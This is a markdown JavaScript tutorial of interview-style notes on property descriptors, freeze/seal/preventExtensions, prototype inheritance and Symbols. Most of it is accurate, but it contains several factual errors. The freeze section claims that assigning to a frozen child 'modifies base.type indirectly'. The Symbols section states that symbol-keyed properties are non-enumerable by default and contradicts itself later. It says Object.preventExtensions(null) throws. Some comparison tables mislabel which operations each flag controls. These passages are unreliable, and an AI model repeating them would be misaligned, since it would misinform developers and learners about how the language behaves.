## ⚡ 12. Internal Operation Visualization

When you write:

```js
const user = { name: "Arjuna" }
```

JS does:

```js
Object.defineProperty(user, "name", {
  value: "Arjuna",
  writable: true,
  enumerable: true,
  configurable: true
})
```

Every property literal defaults to all `true`.

---

## 🧩 13. Special Edge Cases

### (a) Defining descriptor on non-extensible object:

```js
const o = Object.preventExtensions({})
Object.defineProperty(o, "x", { value: 10 }) // ❌ TypeError
```

### (b) Redefining getter/setter on non-configurable property:

```js
const o = {}
Object.defineProperty(o, "x", {
  get() { return 1 },
  configurable: false
})
Object.defineProperty(o, "x", { get() { return 2 } }) // ❌ TypeError
```

### (c) Mixing data + accessor keys:

```js
Object.defineProperty({}, "x", {
  value: 1,
  get() { return 2 } // ❌ Cannot mix
})
```

---

## ⚔️ 14. Comparison Table — Descriptor Flags

| Flag           | Type | Default | Change Value?                 | Delete Property? | Enumerated in Loops? |
| -------------- | ---- | ------- | ----------------------------- | ---------------- | -------------------- |
| `writable`     | Data | `true`  | Controls reassignment         | No               | No                   |
| `configurable` | Both | `true`  | Allows delete or redefinition | Yes              | No                   |
| `enumerable`   | Both | `true`  | Controls loop visibility      | N/A              | Yes                  |

---

## 🧠 15. Rapid Fire (Interview Style)

1. Default descriptor flags for object literals? → `writable:true`, `enumerable:true`, `configurable:true`
2. What does `writable:false` do? → Prevents reassignment.
3. Can you delete a non-configurable property? → No.
4. What happens if you redefine a non-configurable property? → Throws `TypeError`.
5. Can `configurable:false` → `true`? → Never.
6. Can you still mutate an object value if the property is non-writable but value is object? → Yes, nested mutation still works.
7. What’s the difference between `configurable` and `writable`? → `configurable` controls definition/deletion; `writable` controls reassignment.
8. What’s the difference between `Object.freeze()` and `Object.seal()`? → `freeze` locks both write + config; `seal` only config.
9. Can a getter/setter descriptor have a `value` key? → No, invalid.
10. `Object.keys()` ignores which properties? → Non-enumerable.

---

## 🧾 16. Practical Example — Immutable Config

```js
const config = {}
Object.defineProperty(config, "API_KEY", {
  value: "12345",
  writable: false,
  enumerable: false,
  configurable: false
})
config.API_KEY = "54321" // Ignored
delete config.API_KEY // Ignored
for (const k in config) console.log(k) // nothing
```

---

## 🧮 17. Visual Diagram

```
object
 ├─ name
 │   ├─ value: "Arjuna"
 │   ├─ writable: true
 │   ├─ enumerable: true
 │   └─ configurable: true
 ├─ age
 │   ├─ value: 25
 │   ├─ writable: false
 │   ├─ enumerable: true
 │   └─ configurable: false
```

---

## 🧠 18. Common Interview Traps

* **Q:** Can `Object.freeze()` stop nested object modification?
  **A:** No — it’s shallow. Use deep freeze.

* **Q:** Is `configurable:false` enough to make an object immutable?
  **A:** No, only that property is locked; others can still change.

* **Q:** Does `Object.keys()` show non-enumerable properties?
  **A:** No, only enumerable ones.

* **Q:** Are accessor descriptors writable?
  **A:** No `writable` property — control happens via `set()`.

---

## 🧩 19. Advanced — Deep Freeze Utility

```js
function deepFreeze(obj) {
  Object.freeze(obj)
  for (const key of Object.keys(obj)) {
    const val = obj[key]
    if (typeof val === "object" && val !== null) deepFreeze(val)
  }
  return obj
}
```

---

## ⚡ Final Summary

| Concept               | Purpose                           | Default | Immutable Effect |
| --------------------- | --------------------------------- | ------- | ---------------- |
| `writable`            | Prevents reassignment             | `true`  | Partial          |
| `enumerable`          | Hides from loops                  | `true`  | Cosmetic         |
| `configurable`        | Prevents deletion or redefinition | `true`  | Structural       |
| `freeze()`            | Locks all props (shallow)         | N/A     | Full (shallow)   |
| `seal()`              | Prevents deletion & redefinition  | N/A     | Partial          |
| `preventExtensions()` | Blocks new props                  | N/A     | Partial          |

---


# 🧊 **Object.freeze(), Object.seal(), Object.preventExtensions() — Deep Internal Guide**

These three methods are part of JavaScript’s **Object Integrity Controls** — they define how *mutable* or *locked* an object is at runtime.

This isn’t surface-level immutability (like React’s shallow copy immutability).
We’re talking about **descriptor-level immutability** at the engine’s core.

Let’s go full depth — behavior, internal flags, traps, and interview logic.

---

## 🧠 1. Purpose

These methods **restrict changes** to objects in different degrees:

| Method                       | Prevent New Props | Reassign Existing | Redefine/Delete Existing | Changes Descriptor | Lock Depth |
| ---------------------------- | ----------------- | ----------------- | ------------------------ | ------------------ | ---------- |
| `Object.preventExtensions()` | ✅                 | ✅                 | ✅                        | ✅                  | Shallow    |
| `Object.seal()`              | ✅                 | ✅                 | ❌                        | ❌                  | Shallow    |
| `Object.freeze()`            | ✅                 | ❌                 | ❌                        | ❌                  | Shallow    |

---

## ⚙️ 2. `Object.preventExtensions(obj)`

Stops adding **new properties** to an object.

### Behavior:

* Existing properties stay fully modifiable.
* You can delete existing ones.
* But you can’t add any new property.

```js
const user = { name: "Arjuna" }
Object.preventExtensions(user)

user.age = 27 // ❌ ignored or TypeError (in strict mode)
delete user.name // ✅ works
user.name = "Rawat" // ✅ works
```

### Check if extensible:

```js
Object.isExtensible(user) // false
```

---

## 🧩 3. `Object.seal(obj)`

Stronger version of `preventExtensions()`.
It **prevents adding or deleting** properties — and sets all existing properties’ **configurable: false**.

### Behavior:

* You can still reassign existing writable properties.
* You cannot delete properties.
* You cannot redefine descriptors (like making writable → true again).
* You cannot add new properties.

```js
const car = { model: "Tesla", price: 100 }
Object.seal(car)

car.color = "red" // ❌ no new props
delete car.model // ❌ fails
car.model = "BMW" // ✅ works (since writable:true)
```

### Internally:

Each property becomes:

```js
{
  value: "...",
  writable: true,   // unchanged
  enumerable: true, // unchanged
  configurable: false // locked
}
```

### Check:

```js
Object.isSealed(car) // true
Object.isExtensible(car) // false
```

---

## 🧊 4. `Object.freeze(obj)`

Strongest — full lock.
Freezing an object means:

* No new props.
* No deletion.
* No reassignment.
* All descriptors become **writable:false**, **configurable:false**.

```js
const config = { env: "prod", debug: true }
Object.freeze(config)

config.env = "dev" // ❌ ignored
delete config.debug // ❌ ignored
config.newKey = 123 // ❌ ignored

console.log(config.env) // "prod"
```

### Internally:

```js
{
  value: "prod",
  writable: false,
  configurable: false,
  enumerable: true
}
```

### Check:

```js
Object.isFrozen(config) // true
Object.isSealed(config) // true
Object.isExtensible(config) // false
```

---

## 🧩 5. Comparison — How Deep Each Lock Goes

| Operation                      | Normal | preventExtensions | seal | freeze |
| ------------------------------ | ------ | ----------------- | ---- | ------ |
| Add new property               | ✅      | ❌                 | ❌    | ❌      |
| Delete property                | ✅      | ✅                 | ❌    | ❌      |
| Modify existing property value | ✅      | ✅                 | ✅    | ❌      |
| Redefine descriptor            | ✅      | ✅                 | ❌    | ❌      |
| Nested object locked           | ❌      | ❌                 | ❌    | ❌      |

All three are **shallow** — they don’t affect nested objects.

---

## 🔁 6. Deep Locking (Custom)

Use recursion for **deep seal** or **deep freeze**.

### Deep Freeze Utility

```js
function deepFreeze(obj) {
  Object.freeze(obj)
  for (const key of Object.keys(obj)) {
    const val = obj[key]
    if (val && typeof val === "object") deepFreeze(val)
  }
  return obj
}
```

---

## 🔍 7. Behavior in Strict Mode vs Non-strict

| Operation                 | Non-strict Mode  | Strict Mode        |
| ------------------------- | ---------------- | ------------------ |
| Add new prop              | Silently ignored | Throws `TypeError` |
| Delete sealed/frozen prop | Silently ignored | Throws `TypeError` |
| Reassign frozen prop      | Silently ignored | Throws `TypeError` |

---

## ⚙️ 8. Prototype Impact

These methods affect only **own properties**, not the prototype chain.

```js
const base = { type: "base" }
const child = Object.create(base)
Object.freeze(child)

child.type = "child" // modifies base.type indirectly
```

The prototype’s mutability is **independent** of the frozen object.

---

## 🧱 9. Effects on Descriptors

| Method            | configurable | writable  | enumerable | extensible |
| ----------------- | ------------ | --------- | ---------- | ---------- |
| preventExtensions | Unchanged    | Unchanged | Unchanged  | ❌ false    |
| seal              | ❌ false      | Unchanged | Unchanged  | ❌ false    |
| freeze            | ❌ false      | ❌ false   | Unchanged  | ❌ false    |

---

## 🧩 10. Examples Side by Side

### Example 1:

```js
const obj1 = { a: 1 }
Object.preventExtensions(obj1)
obj1.b = 2 // ❌ no
obj1.a = 10 // ✅ yes
delete obj1.a // ✅ yes
```

### Example 2:

```js
const obj2 = { a: 1 }
Object.seal(obj2)
obj2.a = 10 // ✅ yes
delete obj2.a // ❌ no
Object.defineProperty(obj2, 'a', { writable: false }) // ✅ ok (but can’t reverse)
```

### Example 3:

```js
const obj3 = { a: 1 }
Object.freeze(obj3)
obj3.a = 10 // ❌ no
delete obj3.a // ❌ no
Object.defineProperty(obj3, 'a', { writable: true }) // ❌ TypeError
```

---

## 🧠 11. Practical Example — Immutable Config

```js
const ENV = {
  APP_MODE: "production",
  DEBUG: false
}
Object.freeze(ENV)

function updateEnv() {
  ENV.APP_MODE = "dev" // ❌ ignored
}
```

---

## 🧠 12. Checking Integrity Level

### 1️⃣ Extensible Check

```js
Object.isExtensible(obj) // true or false
```

### 2️⃣ Sealed Check

```js
Object.isSealed(obj)
```

### 3️⃣ Frozen Check

```js
Object.isFrozen(obj)
```

---

## ⚔️ 13. Edge Cases

### (a) Works only on objects

```js
Object.freeze(42) // ❌ ignored silently
Object.seal("x") // ❌ ignored
Object.preventExtensions(null) // ❌ throws TypeError
```

### (b) On arrays

```js
const arr = [1,2,3]
Object.freeze(arr)
arr.push(4) // ❌ TypeError
arr[0] = 99 // ❌ ignored
```

### (c) On nested objects

```js
const obj = { inner: { x: 10 } }
Object.freeze(obj)
obj.inner.x = 20 // ✅ still allowed (shallow freeze)
```

---

## 🔥 14. Real-World Use Cases

1. **Configuration Constants**

   ```js
   const CONFIG = Object.freeze({
     API: "https://example.com",
     TIMEOUT: 5000
   })
   ```

2. **Library Safety**
   Prevent user overwriting library internals:

   ```js
   Object.freeze(MyLibrary)
   ```

3. **Immutable Redux State**
   During development (debug safety):

   ```js
   Object.freeze(state)
   ```

4. **Security / Sandbox**
   Lock down globals in untrusted code environments.

---

## 🧾 15. Diagram Summary

```
             ┌──────────────────────┐
             │ preventExtensions()  │
             └──────────────────────┘
                        │
                        ▼
             ┌──────────────────────┐
             │       seal()         │
             │ configurable:false    │
             │ extensible:false      │
             └──────────────────────┘
                        │
                        ▼
             ┌──────────────────────┐
             │       freeze()       │
             │ writable:false        │
             │ configurable:false     │
             │ extensible:false       │
             └──────────────────────┘
```

---

## 🧠 16. Rapid Fire (Interview Style)

1. `Object.preventExtensions()` effect? → Blocks adding new props.
2. Can you still modify existing props after `preventExtensions()`? → Yes.
3. What extra does `Object.seal()` add? → Prevents deleting/redefining props.
4. What’s unique about `Object.freeze()`? → Also blocks modification.
5. Are these deep? → No, shallow only.
6. Can you reverse a frozen object? → No.
7. What happens if you `delete` a frozen property? → Ignored or TypeError (strict mode).
8. How to make nested freeze? → Recursively freeze each object.
9. Is `Object.isFrozen(obj)` true if nested objects aren’t frozen? → Yes.
10. `Object.seal()` internally sets which flag to false? → `configurable:false`.

---

## ⚙️ 17. Interview-Level Traps

**Trap 1:**

```js
const obj = Object.freeze({ nested: { a: 1 } })
obj.nested.a = 2
console.log(obj.nested.a) // 2 ✅ (shallow freeze)
```

**Trap 2:**

```js
const a = {}
Object.preventExtensions(a)
a.b = 2 // ❌ TypeError in strict mode
```

**Trap 3:**

```js
const o = Object.seal({ x: 10 })
Object.defineProperty(o, "x", { configurable: true }) // ❌ TypeError
```

**Trap 4:**

```js
Object.freeze(5) // silently ignored
```

---

## 🧩 18. Summary Table

| Feature              | `preventExtensions` | `seal` | `freeze` |
| -------------------- | ------------------- | ------ | -------- |
| Add new property     | ❌                   | ❌      | ❌        |
| Delete existing      | ✅                   | ❌      | ❌        |
| Reassign property    | ✅                   | ✅      | ❌        |
| Change descriptor    | ✅                   | ❌      | ❌        |
| Nested freeze        | ❌                   | ❌      | ❌        |
| `configurable:false` | ❌                   | ✅      | ✅        |
| `writable:false`     | ❌                   | ❌      | ✅        |
| `isExtensible()`     | false               | false  | false    |

---

## 🧠 19. Real Difference in Short

| Integrity Level | Description                        |
| --------------- | ---------------------------------- |
| **Extensible**  | You can still add new props        |
| **Sealed**      | You can change data, not structure |
| **Frozen**      | You can’t change anything          |

---

## ⚡ Final Takeaway

* Use `Object.preventExtensions()` → when you only want to block new properties.
* Use `Object.seal()` → when structure must be locked, but data still changeable.
* Use `Object.freeze()` → when you want total immutability (shallow).
* Use recursive freeze for **true immutability**.

---



---

# ** Prototypes & Inheritance**

---

## **1️⃣ Core Concept: Objects Inherit from Objects**

JavaScript’s inheritance model is **prototype-based**, not class-based (though ES6 `class` adds syntax sugar).

Each object has a hidden internal link called `[[Prototype]]` that points to another object (its prototype).
When a property or method is accessed, JavaScript looks up that **prototype chain** until it finds it or hits the end (`null`).

---

## **2️⃣ The Prototype Chain**

### **Property Lookup Process**

When you access `obj.prop`, the engine performs:

1. Check if `prop` exists on `obj` itself.
2. If not found, follow `obj.[[Prototype]]` (i.e., `obj.__proto__`).
3. Continue walking up until `[[Prototype]] === null`.
4. If not found, return `undefined`.

Diagram:

```
obj --> [[Prototype]] --> parent --> [[Prototype]] --> Object.prototype --> null
```

---

## **3️⃣ Accessing & Modifying Prototype**

| Operation                           | Description                                                |
| ----------------------------------- | ---------------------------------------------------------- |
| `Object.getPrototypeOf(obj)`        | Get prototype                                              |
| `Object.setPrototypeOf(obj, proto)` | Set prototype                                              |
| `obj.__proto__`                     | Legacy getter/setter for `[[Prototype]]` (not recommended) |
| `Object.create(proto)`              | Create new object with given prototype                     |

Example:

```js
const animal = { eats: true };
const dog = Object.create(animal);
dog.barks = true;

console.log(dog.eats); // true (inherited)
console.log(Object.getPrototypeOf(dog) === animal); // true
```

---

## **4️⃣ Constructor Functions and `.prototype`**

Every **function** in JavaScript (except arrow functions) automatically gets a `.prototype` property — an object that becomes the prototype of instances created with `new`.

Example:

```js
function Person(name) {
  this.name = name;
}
Person.prototype.sayHi = function() {
  console.log(`Hi, I'm ${this.name}`);
};

const p1 = new Person('Arjuna');
p1.sayHi(); // "Hi, I'm Arjuna"
```

Mechanism:

* When `new Person()` runs:

  * A new empty object `{}` is created.
  * That object’s internal `[[Prototype]]` is set to `Person.prototype`.
  * `Person` runs with `this` bound to the new object.
  * If no other object is returned, that object is returned automatically.

---

## **5️⃣ Prototype Link Visualization**

```
p1 ---> [[Prototype]] ---> Person.prototype ---> [[Prototype]] ---> Object.prototype ---> null
```

* `p1.sayHi` not found → check `Person.prototype`
* `toString` not found → check `Object.prototype`

---

## **6️⃣ `constructor` Property**

Every default `.prototype` has a `constructor` pointing back to the function.

```js
console.log(Person.prototype.constructor === Person); // true
```

If you manually replace `.prototype`, you lose `constructor` unless you reassign it.

```js
function User() {}
User.prototype = { greet() {} };
console.log(User.prototype.constructor); // undefined

// fix
User.prototype.constructor = User;
```

---

## **7️⃣ `Object.create()` and Null Prototypes**

### **Standard Inheritance**

```js
const human = { species: 'Homo sapiens' };
const child = Object.create(human);
console.log(child.species); // "Homo sapiens"
```

### **Object.create(null)**

Creates an object **without** `Object.prototype`:

```js
const pure = Object.create(null);
console.log(pure.toString); // undefined
```

Useful for dictionary-like structures with no inherited keys.

---

## **8️⃣ Shadowing (Property Overriding)**

If a property exists both on the object and in its prototype, the object’s own property **shadows** the inherited one.

```js
const proto = { a: 1 };
const obj = Object.create(proto);
obj.a = 2;
console.log(obj.a); // 2 (own)
console.log(proto.a); // 1 (unchanged)
```

Deletion reveals the prototype’s version:

```js
delete obj.a;
console.log(obj.a); // 1
```

---

## **9️⃣ Prototype Mutation**

If you modify the prototype **after** instances are created, all instances see the change (since they share the same prototype reference).

```js
function Dog() {}
const d1 = new Dog();
Dog.prototype.bark = function() { console.log('woof'); };
d1.bark(); // "woof"
```

If you **replace** the entire prototype object, existing instances won’t see it — they still point to the old prototype.

---

## **🔟 Inheritance Between Constructor Functions**

You can chain prototypes to simulate classical inheritance.

```js
function Animal(name) {
  this.name = name;
}
Animal.prototype.speak = function() {
  console.log(this.name + ' makes a noise.');
};

function Dog(name) {
  Animal.call(this, name); // inherit properties
}
Dog.prototype = Object.create(Animal.prototype); // inherit methods
Dog.prototype.constructor = Dog; // restore constructor

Dog.prototype.speak = function() {
  console.log(this.name + ' barks.');
};

const d = new Dog('Tommy');
d.speak(); // "Tommy barks."
```

---

## **11️⃣ `class` Syntax — Syntactic Sugar**

`class` in ES6 is just a cleaner way to define prototype chains.

```js
class Animal {
  constructor(name) { this.name = name; }
  speak() { console.log(this.name + ' makes a noise.'); }
}

class Dog extends Animal {
  speak() { console.log(this.name + ' barks.'); }
}

const d = new Dog('Tommy');
d.speak(); // "Tommy barks."
```

Under the hood:

* `Animal` = function constructor.
* `Animal.prototype.speak` → method.
* `Dog.prototype.__proto__ = Animal.prototype`.
* `Dog.__proto__ = Animal` for static inheritance.

---

## **12️⃣ Prototype Chain with Classes**

```
d ---> Dog.prototype ---> Animal.prototype ---> Object.prototype ---> null
```

Static method chain:

```
Dog ---> Animal ---> Function.prototype ---> Object.prototype
```

---

## **13️⃣ Checking Prototypes**

| Operation                                  | Meaning                                                          |
| ------------------------------------------ | ---------------------------------------------------------------- |
| `obj instanceof Constructor`               | Checks if Constructor.prototype appears in obj’s prototype chain |
| `Constructor.prototype.isPrototypeOf(obj)` | Same logic                                                       |
| `Object.getPrototypeOf(obj)`               | Returns direct prototype                                         |
| `obj.hasOwnProperty('key')`                | Checks only own props, not inherited                             |

Example:

```js
console.log(d instanceof Dog); // true
console.log(d instanceof Animal); // true
console.log(Object.getPrototypeOf(d) === Dog.prototype); // true
```

---

## **14️⃣ Inheritance vs Composition**

* **Inheritance** (prototype chain): reuses behavior through `[[Prototype]]`.
* **Composition**: reuses behavior by combining functions/objects manually.

Prefer **composition** when inheritance depth becomes complex — easier to reason about and test.

---

## **15️⃣ Prototype Gotchas**

### **a) Changing Prototype is Expensive**

Changing `__proto__` dynamically forces engine to reoptimize. Avoid runtime changes.

```js
Object.setPrototypeOf(obj, newProto); // slow
```

### **b) Primitive Wrappers Have Prototypes Too**

```js
(123).toString(); // number → boxed → Number.prototype.toString()
```

### **c) Arrow Functions Have No `prototype`**

```js
const f = () => {};
console.log(f.prototype); // undefined
```

### **d) `Object.prototype` is the End**

Every chain ends at `Object.prototype`, whose `[[Prototype]]` = `null`.

---

## **16️⃣ Inheritance of Built-ins**

Example:

```js
class CustomArray extends Array {
  first() { return this[0]; }
}
const a = new CustomArray(1, 2, 3);
console.log(a.first()); // 1
```

`CustomArray` inherits all methods from `Array.prototype`.

---

## **17️⃣ Prototype vs **proto** vs prototype**

| Term            | Belongs To           | Description                                                  |
| --------------- | -------------------- | ------------------------------------------------------------ |
| `prototype`     | Function             | Object assigned as prototype for instances created via `new` |
| `__proto__`     | Object               | Actual internal `[[Prototype]]` link                         |
| `[[Prototype]]` | Hidden internal slot | True linkage reference used by JS engine                     |

---

## **18️⃣ Rapid-Fire Q/A**

**Q:** What is prototype-based inheritance?
**A:** Objects delegate property access to their prototype chain.

**Q:** How to check if property is own?
**A:** `obj.hasOwnProperty(key)` or `Object.prototype.hasOwnProperty.call(obj, key)`.

**Q:** What’s `Object.create(null)` used for?
**A:** Creates an object with no prototype — pure dictionary.

**Q:** What’s the difference between `prototype` and `__proto__`?
**A:** `prototype` is on constructor functions; `__proto__` is on actual objects.

**Q:** What’s the prototype of functions?
**A:** `Function.prototype`.

**Q:** What’s the end of every prototype chain?
**A:** `Object.prototype`, whose `[[Prototype]]` = `null`.

**Q:** How does `class` inheritance work internally?
**A:** `extends` sets up `SubClass.prototype.__proto__ = SuperClass.prototype`.

**Q:** Can primitives have prototypes?
**A:** Temporarily boxed — `new Number(123)` has prototype, but `123` doesn’t.

---

## **19️⃣ Visual Recap**

```
Constructor Function
   │
   ├── .prototype (shared methods)
   │
   ▼
Instances ---> [[Prototype]] link ---> Constructor.prototype ---> Object.prototype ---> null
```

---

## **20️⃣ Interview Summary (One-liner)**

> “JS uses prototype-based inheritance: objects delegate property lookup through their prototype chain. Functions’ `.prototype` defines what instances created with `new` inherit. Classes are just syntactic sugar over this model.”

---

# 🧩 **Symbols & Well-Known Symbols in JavaScript — Complete Deep-Dive**

Symbols are one of JavaScript’s **primitive data types** — unique, immutable identifiers used for hidden or special property keys.
They power core language mechanics (like `for...of`, `instanceof`, `toString`, etc.) through **Well-Known Symbols**.

Let’s break this down completely — internal behavior, creation, registry, and how engines actually use them.

---

## 🧠 1. What Is a Symbol?

A **Symbol** is a *unique and immutable* primitive value, often used as an object key that won’t clash with others.

```js
const id = Symbol("id")
const user = { name: "Arjuna", [id]: 123 }
console.log(user) // { name: 'Arjuna', [Symbol(id)]: 123 }
```

Each `Symbol()` call returns a **unique** value, even if the description is the same.

```js
Symbol("a") === Symbol("a") // false
```

So unlike strings, **Symbols are guaranteed to be unique.**

---

## ⚙️ 2. Why Symbols Exist

They solve two problems:

1. **Hidden object properties** — no accidental override.
2. **Meta-programming hooks** — customizing how built-in operations behave (via Well-Known Symbols).

---

## 🧱 3. Type & Nature

* Type: `"symbol"`
* Immutable
* Can’t be implicitly converted to string
* Can be explicitly converted using `.toString()` or `String()`

```js
const s = Symbol("test")
String(s) // 'Symbol(test)'
s + '' // ❌ TypeError
```

---

## 🧩 4. Symbols as Object Keys

Symbol properties are **non-enumerable by default** — they don’t appear in:

* `for...in`
* `Object.keys()`
* `JSON.stringify()`

But they can be accessed via:

* `Object.getOwnPropertySymbols(obj)`
* `Reflect.ownKeys(obj)` (includes strings + symbols)

```js
const sym = Symbol("secret")
const obj = { visible: true, [sym]: 42 }

Object.keys(obj) // ['visible']
Object.getOwnPropertySymbols(obj) // [Symbol(secret)]
Reflect.ownKeys(obj) // ['visible', Symbol(secret)]
```

---

## ⚔️ 5. Symbol Description

Used just for debugging/logging — has **no functional meaning**.

```js
const token = Symbol("api-token")
token.description // "api-token"
```

---

## 🔩 6. Global Symbol Registry

Symbols created via `Symbol()` are **unique and private**.
But sometimes, you want shared symbols (same across modules).
That’s what the **Global Symbol Registry** is for.

### `Symbol.for(key)`

* Reuses existing symbol with the same key, or creates one.

### `Symbol.keyFor(symbol)`

* Returns the key of a symbol in the registry.

```js
const a = Symbol.for("shared")
const b = Symbol.for("shared")
console.log(a === b) // true

Symbol.keyFor(a) // "shared"
```

### Important:

* `Symbol.for()` stores symbols globally.
* `Symbol()` creates local-only ones.

---

## ⚙️ 7. Symbol Comparison Summary

| Method               | Shared?  | Keyed? | Description used?    |
| -------------------- | -------- | ------ | -------------------- |
| `Symbol(desc)`       | ❌        | ❌      | Only for debug       |
| `Symbol.for(key)`    | ✅ Global | ✅      | Used as registry key |
| `Symbol.keyFor(sym)` | ✅        | ✅      | Retrieves global key |

---

## 🧩 8. Internal Mechanics

Every object property has a *property key* that is either:

1. A string, or
2. A Symbol.

The engine stores symbols in a separate internal slot.
This is why symbols **never collide** with string keys, even if same text.

---

## ⚡ 9. Real Use Cases

1. **Hidden metadata**

   ```js
   const ID = Symbol("id")
   const user = { name: "Arjuna", [ID]: 1001 }
   console.log(user[ID]) // 1001
   ```
2. **Framework internals (React, etc.)**

   ```js
   const REACT_ELEMENT_TYPE = Symbol.for("react.element")
   ```
3. **Custom iteration, coercion, instanceof**
   → via Well-Known Symbols (explained next)

---

# 🧭 10. Well-Known Symbols — The Heart of Meta Programming

These are built-in symbols that define how JS internals behave.
They act as *hooks* for language-level operations.

---

## ⚙️ 11. List of Well-Known Symbols

| Symbol                                      | Triggered When                    | Purpose                     |
| ------------------------------------------- | --------------------------------- | --------------------------- |
| **Symbol.iterator**                         | `for...of`, spread, destructuring | Defines default iteration   |
| **Symbol.asyncIterator**                    | `for await...of`                  | Defines async iteration     |
| **Symbol.toStringTag**                      | `Object.prototype.toString()`     | Custom tag for `[object X]` |
| **Symbol.hasInstance**                      | `instanceof` operator             | Custom `instanceof` logic   |
| **Symbol.toPrimitive**                      | Object-to-primitive coercion      | Define custom conversion    |
| **Symbol.isConcatSpreadable**               | `Array.prototype.concat()`        | Control array flattening    |
| **Symbol.match**                            | `String.prototype.match()`        | Custom regex matching       |
| **Symbol.replace**                          | `String.prototype.replace()`      | Custom replace behavior     |
| **Symbol.search**                           | `String.prototype.search()`       | Custom search behavior      |
| **Symbol.split**                            | `String.prototype.split()`        | Custom split behavior       |
| **Symbol.species**                          | Subclass constructors             | Define derived return type  |
| **Symbol.unscopables**                      | `with` statement                  | Exclude props from scope    |
| **Symbol.dispose**, **Symbol.asyncDispose** | Resource disposal (ES2023+)       | Controlled cleanup          |

---

## 🧩 12. Symbol.iterator Example

```js
const range = {
  start: 1,
  end: 3,
  [Symbol.iterator]() {
    let cur = this.start
    return {
      next: () => ({
        value: cur,
        done: cur++ > this.end
      })
    }
  }
}
for (const n of range) console.log(n)
```

Output:

```
1
2
3
```

---

## ⚙️ 13. Symbol.asyncIterator Example

```js
const asyncRange = {
  start: 1,
  end: 3,
  async *[Symbol.asyncIterator]() {
    for (let i = this.start; i <= this.end; i++) {
      await new Promise(r => setTimeout(r, 100))
      yield i
    }
  }
}
for await (const x of asyncRange) console.log(x)
```

---

## 🧩 14. Symbol.toPrimitive

Defines custom conversion when object is coerced to primitive.

```js
const obj = {
  x: 10,
  y: 5,
  [Symbol.toPrimitive](hint) {
    return hint === "string" ? `${this.x},${this.y}` : this.x + this.y
  }
}
console.log(+obj)       // 15
console.log(`${obj}`)   // "10,5"
```

---

## ⚔️ 15. Symbol.toStringTag

Customize `Object.prototype.toString()` result.

```js
const coll = {
  [Symbol.toStringTag]: "Collection"
}
Object.prototype.toString.call(coll) // "[object Collection]"
```

---

## 🧩 16. Symbol.hasInstance

Overrides `instanceof` behavior.

```js
class Range {
  static [Symbol.hasInstance](obj) {
    return obj && typeof obj.start === "number"
  }
}
console.log({ start: 1 } instanceof Range) // true
```

---

## ⚙️ 17. Symbol.species

Controls constructor used in derived operations (like `.map()` on subclasses).

```js
class CustomArray extends Array {
  static get [Symbol.species]() { return Array }
}
const a = new CustomArray(1, 2, 3)
const b = a.map(x => x * 2)
console.log(b instanceof CustomArray) // false
```

---

## 🧩 18. Symbol.isConcatSpreadable

Controls whether arrays or array-like objects are flattened in `concat()`.

```js
const arr = [1, 2]
const arrLike = { 0: 3, 1: 4, length: 2, [Symbol.isConcatSpreadable]: true }
console.log(arr.concat(arrLike)) // [1,2,3,4]
```

---

## ⚙️ 19. Symbol.match / replace / search / split

These let objects behave like regexes.

```js
const matcher = {
  [Symbol.match](str) { return str.includes("JS") ? ["JS"] : null }
}
"Learn JS".match(matcher) // ["JS"]
```

---

## 🧩 20. Symbol.unscopables

Used with the `with` statement (rare).

```js
Array.prototype[Symbol.unscopables]
// hides certain props like 'find', 'keys', etc. inside `with`
```

---

## ⚙️ 21. Newer Symbols (ES2023+)

### `Symbol.dispose` & `Symbol.asyncDispose`

Used in **using declarations** (resource cleanup).

```js
{
  using file = openFile("data.txt")
  // auto-disposed at end of block
}
```

---

## ⚔️ 22. Comparison Table — Core vs Well-Known Symbols

| Type              | Created By                 | Scope     | Purpose                       |
| ----------------- | -------------------------- | --------- | ----------------------------- |
| User Symbol       | `Symbol()`, `Symbol.for()` | User code | Hidden keys / safe properties |
| Well-Known Symbol | Built-in                   | Global    | Hooks into JS internals       |

---

## 🧠 23. Rapid Fire (Interview Mode)

1. Is `Symbol("a") === Symbol("a")`? → No.
2. Can symbols be used as property keys? → Yes.
3. Are symbol keys enumerable? → No.
4. How to access symbol keys? → `Object.getOwnPropertySymbols()`.
5. What’s `Symbol.for()` used for? → Global shared symbols.
6. What’s `Symbol.keyFor()`? → Returns registry key.
7. What’s `Symbol.iterator` for? → Defines default iteration.
8. What’s `Symbol.toPrimitive` used for? → Custom object coercion.
9. What’s the default `Symbol.toStringTag` for arrays? → `"Array"`.
10. Are symbols serializable via JSON? → No.
11. Do symbols collide with string keys? → Never.
12. Can symbols be cloned with `Object.assign()`? → Yes, if enumerable.
13. Can you use `in` with a symbol key? → Yes.
14. Are symbol properties part of prototype chain lookups? → Yes, normal lookup rules apply.

---

## 🧩 24. Common Traps

### Trap 1 — Hidden Symbol Keys

```js
const s = Symbol('x')
const o = { [s]: 1 }
console.log(Object.keys(o)) // []
```

### Trap 2 — JSON.stringify ignores Symbols

```js
JSON.stringify({ [Symbol()]: 1 }) // "{}"
```

### Trap 3 — Symbol equality confusion

```js
Symbol.for("x") === Symbol.for("x") // true
Symbol("x") === Symbol("x") // false
```

### Trap 4 — Implicit coercion error

```js
alert(Symbol("id")) // TypeError
```

---

## 🧾 25. Diagram — Symbol Relationship

```
┌──────────────────────────┐
│   Symbol("id")           │
│   ├─ unique value         │
│   ├─ local scope          │
│   └─ not in registry      │
└──────────────────────────┘

┌──────────────────────────┐
│   Symbol.for("shared")   │
│   ├─ same across files    │
│   ├─ stored globally      │
│   └─ retrievable via key  │
└──────────────────────────┘
```

---

## 🧠 26. Real-World Use Cases

1. **Framework internals (React, Angular)**

   ```js
   Symbol.for("react.element")
   Symbol.for("nodejs.util.inspect.custom")
   ```

2. **Private data in public objects**

   ```js
   const PRIVATE = Symbol("private")
   const user = { name: "A", [PRIVATE]: 123 }
   ```

3. **Custom iteration**

   ```js
   const obj = {
     *[Symbol.iterator]() { yield 1; yield 2 }
   }
   ```

4. **Custom coercion**

   ```js
   obj[Symbol.toPrimitive] = () => 42
   +obj // 42
   ```

---

## ⚙️ 27. Summary Table — Most Common Well-Known Symbols

| Symbol                                          | Operation Hooked              | Description               |
| ----------------------------------------------- | ----------------------------- | ------------------------- |
| `Symbol.iterator`                               | `for...of`, spread            | Defines sync iteration    |
| `Symbol.asyncIterator`                          | `for await...of`              | Defines async iteration   |
| `Symbol.toPrimitive`                            | Type coercion                 | Custom conversion         |
| `Symbol.toStringTag`                            | `Object.prototype.toString()` | Custom tag                |
| `Symbol.hasInstance`                            | `instanceof`                  | Custom type check         |
| `Symbol.species`                                | Derived constructors          | Control subclass instance |
| `Symbol.match` / `replace` / `split` / `search` | String methods                | Custom regex behavior     |
